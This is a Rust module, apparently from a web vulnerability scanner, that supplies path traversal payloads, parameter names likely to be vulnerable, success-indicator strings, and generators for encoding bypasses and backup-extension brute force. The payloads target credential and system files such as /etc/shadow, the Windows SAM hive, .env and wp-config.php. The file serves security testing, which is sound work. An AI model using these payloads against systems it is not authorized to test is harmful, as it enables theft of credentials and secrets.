//! Path Traversal payloads for detecting directory traversal vulnerabilities.
//!
//! This module provides payloads for detecting path traversal (directory traversal)
//! vulnerabilities on different operating systems.

/// Path traversal payloads for different operating systems
pub const PATH_TRAVERSAL_PAYLOADS: &[(&str, &str)] = &[
    // Basic traversal
    ("../", "Single directory traversal"),
    ("../../", "Double directory traversal"),
    ("../../../", "Triple directory traversal"),
    ("../../../../", "Quadruple directory traversal"),
    ("../../../../../", "Quintuple directory traversal"),
    // Absolute path traversal
    ("/etc/passwd", "Absolute path to passwd"),
    ("/etc/shadow", "Absolute path to shadow"),
    ("/etc/group", "Absolute path to group"),
    ("/etc/hosts", "Absolute path to hosts"),
    ("/etc/motd", "Absolute path to motd"),
    ("/etc/issue", "Absolute path to issue"),
    // Windows paths
    ("..\\..\\", "Windows directory traversal"),
    ("..\\..\\..\\", "Windows double directory traversal"),
    ("C:\\Windows\\win.ini", "Windows system file"),
    (
        "C:\\Windows\\System32\\drivers\\etc\\hosts",
        "Windows hosts file",
    ),
    ("C:\\boot.ini", "Windows boot file"),
    // Null byte injection (legacy)
    ("../%00", "Null byte traversal"),
    ("../%00.txt", "Null byte with extension"),
    // URL encoded traversal
    ("%2e%2e%2f", "URL-encoded ../"),
    ("%2e%2e%5c", "URL-encoded ..\\"),
    ("%252e%252e%255c", "Double URL-encoded ..\\"),
    // Unicode/UTF-8 encoded traversal
    ("..%c0%af", "UTF-8 encoded / (overlong)"),
    ("..%c1%9c", "UTF-8 encoded \\ (overlong)"),
    // Mixed encoding
    ("..%252f", "Mixed encoded / "),
    ("%2e%2e%255c", "Mixed encoded ..\\"),
    // Bypass attempts
    ("....//", "Double dot with slash"),
    ("..../", "Triple dot with slash"),
    ("..\\/", "Mixed backslash and slash"),
    ("/..", "Leading slash traversal"),
    ("\\..\\", "Leading backslash traversal"),
    // Common sensitive files
    ("/.env", "Environment file"),
    ("/.git/config", "Git config"),
    ("/.htaccess", "Apache config"),
    ("/.htpasswd", "Apache password file"),
    ("/wp-config.php", "WordPress config"),
    ("/configuration.php", "Generic config file"),
    ("/settings.ini", "Settings file"),
    ("/backup.zip", "Backup file"),
    ("/backup.sql", "SQL backup"),
    ("/database.sql", "Database dump"),
    // Log files
    ("/var/log/apache2/access.log", "Apache access log"),
    ("/var/log/apache2/error.log", "Apache error log"),
    ("/var/log/nginx/access.log", "Nginx access log"),
    ("/var/log/nginx/error.log", "Nginx error log"),
    // Windows specific sensitive files
    ("C:\\Windows\\System32\\config\\SAM", "Windows SAM database"),
    (
        "C:\\Windows\\System32\\config\\SYSTEM",
        "Windows SYSTEM hive",
    ),
    (
        "C:\\Windows\\System32\\config\\SECURITY",
        "Windows SECURITY hive",
    ),
    (
        "C:\\Windows\\System32\\drivers\\etc\\hosts",
        "Windows hosts file",
    ),
    // Linux specific sensitive files
    ("/proc/self/environ", "Process environment"),
    ("/proc/version", "Kernel version"),
    ("/proc/cpuinfo", "CPU info"),
    ("/proc/meminfo", "Memory info"),
    ("/etc/crontab", "Crontab file"),
    ("/etc/cron.d/", "Cron directory"),
    ("/etc/sudoers", "Sudoers file"),
    ("/etc/ssh/sshd_config", "SSH config"),
];

/// Parameters that might be vulnerable to path traversal
pub const PATH_TRAVERSAL_PARAMS: &[&str] = &[
    "file",
    "filename",
    "path",
    "filepath",
    "doc",
    "document",
    "page",
    "template",
    "module",
    "include",
    "load",
    "read",
    "source",
    "data",
    "url",
    "uri",
    "image",
    "img",
    "photo",
    "picture",
    "avatar",
    "download",
    "export",
    "import",
    "backup",
    "restore",
    "config",
    "configuration",
    "settings",
    "view",
    "show",
    "open",
];

/// File extensions to test
pub const FILE_EXTENSIONS: &[&str] = &[
    ".txt", ".php", ".asp", ".aspx", ".jsp", ".py", ".html", ".htm", ".cfg", ".conf", ".config",
    ".ini", ".inc", ".log", ".bak", ".backup", ".sql", ".db", ".sqlite", ".json", ".xml", ".yaml",
    ".yml",
];

/// Indicators that path traversal was successful
pub const PATH_TRAVERSAL_SUCCESS_INDICATORS: &[&str] = &[
    "root:x:",
    "daemon:x:",
    "bin/x:",
    "[extensions]",
    "[core]",
    "<?php",
    "<?",
    "<html",
    "<!DOCTYPE",
    "root:",
    "total ",
    "drwx",
    "-rw-r",
    "File not found",
    "No such file",
    "Cannot open",
    "Access denied",
    "Permission denied",
    "Forbidden",
    "root@",
    "admin@",
    "password",
    "secret",
    "api_key",
    "token",
    "private",
    "database",
    "mysql",
    "postgres",
];

/// Create path traversal payloads
pub fn create_path_traversal_payloads() -> Vec<(&'static str, &'static str)> {
    PATH_TRAVERSAL_PAYLOADS.to_vec()
}

/// Generate blind path traversal payloads (timing-based detection).
/// These payloads try to access files that cause measurable delays.
pub fn generate_blind_traversal_payloads() -> Vec<(&'static str, &'static str)> {
    vec![
        // Large files that cause delay
        ("/dev/urandom", "Unix random device (large read)"),
        ("/dev/zero", "Unix zero device (large read)"),
        ("/proc/kcore", "Kernel memory (large read)"),
        ("/var/log/syslog", "Syslog (potentially large)"),
        // Windows large files
        (
            "C:\\Windows\\System32\\config\\SYSTEM",
            "Windows SYSTEM hive",
        ),
        ("C:\\Windows\\System32\\config\\SAM", "Windows SAM database"),
    ]
}

/// Generate extension brute-force payloads for a given base path.
/// Tests common backup and config file extensions.
pub fn generate_extension_bruteforce(base_path: &str) -> Vec<String> {
    let extensions = vec![
        ".bak",
        ".old",
        ".swp",
        ".orig",
        ".save",
        ".tmp",
        ".copy",
        ".backup",
        ".dist",
        ".dist.orig",
        "~",
        ".save.1",
        ".old.1",
        ".bak.1",
    ];

    extensions
        .into_iter()
        .map(|ext| format!("{}{}", base_path, ext))
        .collect()
}

/// Generate encoding bypass variants for path traversal.
pub fn generate_encoding_bypasses(payload: &str) -> Vec<(String, &'static str)> {
    let mut bypasses = Vec::new();

    // Double URL encoding
    let double_encoded: String = payload
        .chars()
        .map(|c| {
            let s = c.to_string();
            let encoded = urlencoding::encode(&s);
            let double = urlencoding::encode(encoded.as_ref());
            double.to_string()
        })
        .collect();
    bypasses.push((double_encoded, "Double URL encoded"));

    // Mixed encoding (some chars encoded, some not)
    let mixed: String = payload
        .chars()
        .enumerate()
        .map(|(i, c)| {
            if i % 2 == 0 {
                urlencoding::encode(&c.to_string()).to_string()
            } else {
                c.to_string()
            }
        })
        .collect();
    bypasses.push((mixed, "Mixed encoding"));

    // Unicode normalization bypass
    let unicode_normalized: String = payload
        .chars()
        .map(|c| {
            if c == '/' {
                "\u{ff0f}".to_string() // Fullwidth solidus
            } else if c == '\\' {
                "\u{ff3c}".to_string() // Fullwidth reverse solidus
            } else if c == '.' {
                "\u{ff0e}".to_string() // Fullwidth full stop
            } else {
                c.to_string()
            }
        })
        .collect();
    bypasses.push((unicode_normalized, "Unicode fullwidth bypass"));

    // Null byte injection (for legacy systems)
    if !payload.contains('\0') {
        let with_null = format!("{}\0", payload);
        bypasses.push((with_null, "Null byte injection"));
    }

    // Tab/newline injection
    let with_tab = payload.replace('/', "/\t");
    bypasses.push((with_tab, "Tab injection"));

    let with_newline = payload.replace('/', "/\n");
    bypasses.push((with_newline, "Newline injection"));

    bypasses
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn path_traversal_payloads_not_empty() {
        assert!(!PATH_TRAVERSAL_PAYLOADS.is_empty());
        assert!(PATH_TRAVERSAL_PAYLOADS.len() > 20);
    }

    #[test]
    fn path_traversal_params_not_empty() {
        assert!(!PATH_TRAVERSAL_PARAMS.is_empty());
    }

    #[test]
    fn file_extensions_not_empty() {
        assert!(!FILE_EXTENSIONS.is_empty());
    }

    #[test]
    fn path_traversal_success_indicators_not_empty() {
        assert!(!PATH_TRAVERSAL_SUCCESS_INDICATORS.is_empty());
    }

    #[test]
    fn create_path_traversal_payloads_not_empty() {
        let payloads = create_path_traversal_payloads();
        assert!(!payloads.is_empty());
        assert!(payloads.len() > 20);
    }

    #[test]
    fn generate_blind_payloads_not_empty() {
        let payloads = generate_blind_traversal_payloads();
        assert!(!payloads.is_empty());
    }

    #[test]
    fn generate_extension_bruteforce_creates_variants() {
        let payloads = generate_extension_bruteforce("/etc/passwd");
        assert!(payloads.len() >= 10);
        assert!(payloads.iter().any(|p| p.contains(".bak")));
        assert!(payloads.iter().any(|p| p.contains(".old")));
        assert!(payloads.iter().any(|p| p.contains("~")));
    }

    #[test]
    fn generate_encoding_bypasses_returns_variants() {
        let bypasses = generate_encoding_bypasses("../../../etc/passwd");
        assert!(bypasses.len() >= 4);
        assert!(bypasses.iter().any(|(_, desc)| desc.contains("Double")));
        assert!(bypasses.iter().any(|(_, desc)| desc.contains("Mixed")));
    }

    #[test]
    fn generate_encoding_bypasses_adds_null_byte() {
        let bypasses = generate_encoding_bypasses("test");
        assert!(bypasses.iter().any(|(_, desc)| desc.contains("Null")));
    }
}
